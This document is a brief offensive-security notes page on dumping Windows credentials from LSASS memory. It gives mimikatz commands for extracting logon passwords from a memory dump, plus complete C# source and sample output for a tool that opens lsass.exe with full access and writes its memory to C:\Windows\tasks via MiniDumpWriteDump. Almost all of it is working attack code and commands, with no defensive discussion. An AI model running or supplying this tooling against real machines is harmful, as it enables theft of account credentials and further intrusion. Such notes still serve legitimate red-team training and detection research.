# Dump Credentials

## Memory Dump

* Create dump file from _**lsass.exe**_ via Task Manager and then upload to other Windows to use _**mimikatz.exe**_

```bash
C:\>mimikatz

# Use minidump module to load lsass memory dump
mimikatz # sekurlsa::minidump lsass.DMP

mimikatz # sekurlsa::logonpasswords
```

## MiniDumpWriteDump

* Win32 API
* Task Manager and ProcDump are using this API to dump credentials

```csharp
using System;
using System.Diagnostics;
using System.IO;
using System.Runtime.InteropServices;

namespace MiniDump
{
    public class Program
    {
        static int MiniDumpWithFullMemory = 2;
        static UInt32 PROCESS_ALL_ACCESS = 0x001F0FFF;

        [DllImport("Dbghelp.dll")]
        static extern bool MiniDumpWriteDump(IntPtr hProcess, int ProcessId, IntPtr hFile, int DumpType, IntPtr ExceptionParam, IntPtr UserStreamParam, IntPtr CallbackParam);

        [DllImport("kernel32.dll")]
        static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, int processId);

        public static void Main(string[] args)
        {
            // Get the PID of lsass.exe
            Process[] lsass = Process.GetProcessesByName("lsass");
            int lsass_pid = lsass[0].Id;
            Console.WriteLine($"Got lsass.exe PID: {lsass_pid}.");

            // Get a handle on LSASS
            IntPtr handle = OpenProcess(PROCESS_ALL_ACCESS, false, lsass_pid);
            Console.WriteLine($"Got a handle on lsass.exe: {handle}.");

            // Dump LSASS process to file
            string filePath = "C:\\Windows\\tasks\\lsass.dmp";
            FileStream dumpFile = new FileStream(filePath, FileMode.Create);
            bool dumped = MiniDumpWriteDump(handle, lsass_pid, dumpFile.SafeFileHandle.DangerousGetHandle(), MiniDumpWithFullMemory, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
            if (dumped)
            {
                Console.WriteLine($"Dumped LSASS memory to {filePath}.");
            }
            else
            {
                Console.WriteLine($"Error dumping LSASS memory: {Marshal.GetLastWin32Error()}");
            }
        }
    }
}
```

```bash
C:\Users\jieliau\Desktop>MiniDump.exe
Got lsass.exe PID: 688.
Got a handle on lsass.exe: 776.
Dumped LSASS memory to C:\Windows\tasks\lsass.dmp.
```

```bash
C:\>mimikatz

# Use minidump module to load lsass memory dump
mimikatz # sekurlsa::minidump lsass.DMP

mimikatz # sekurlsa::logonpasswords
```
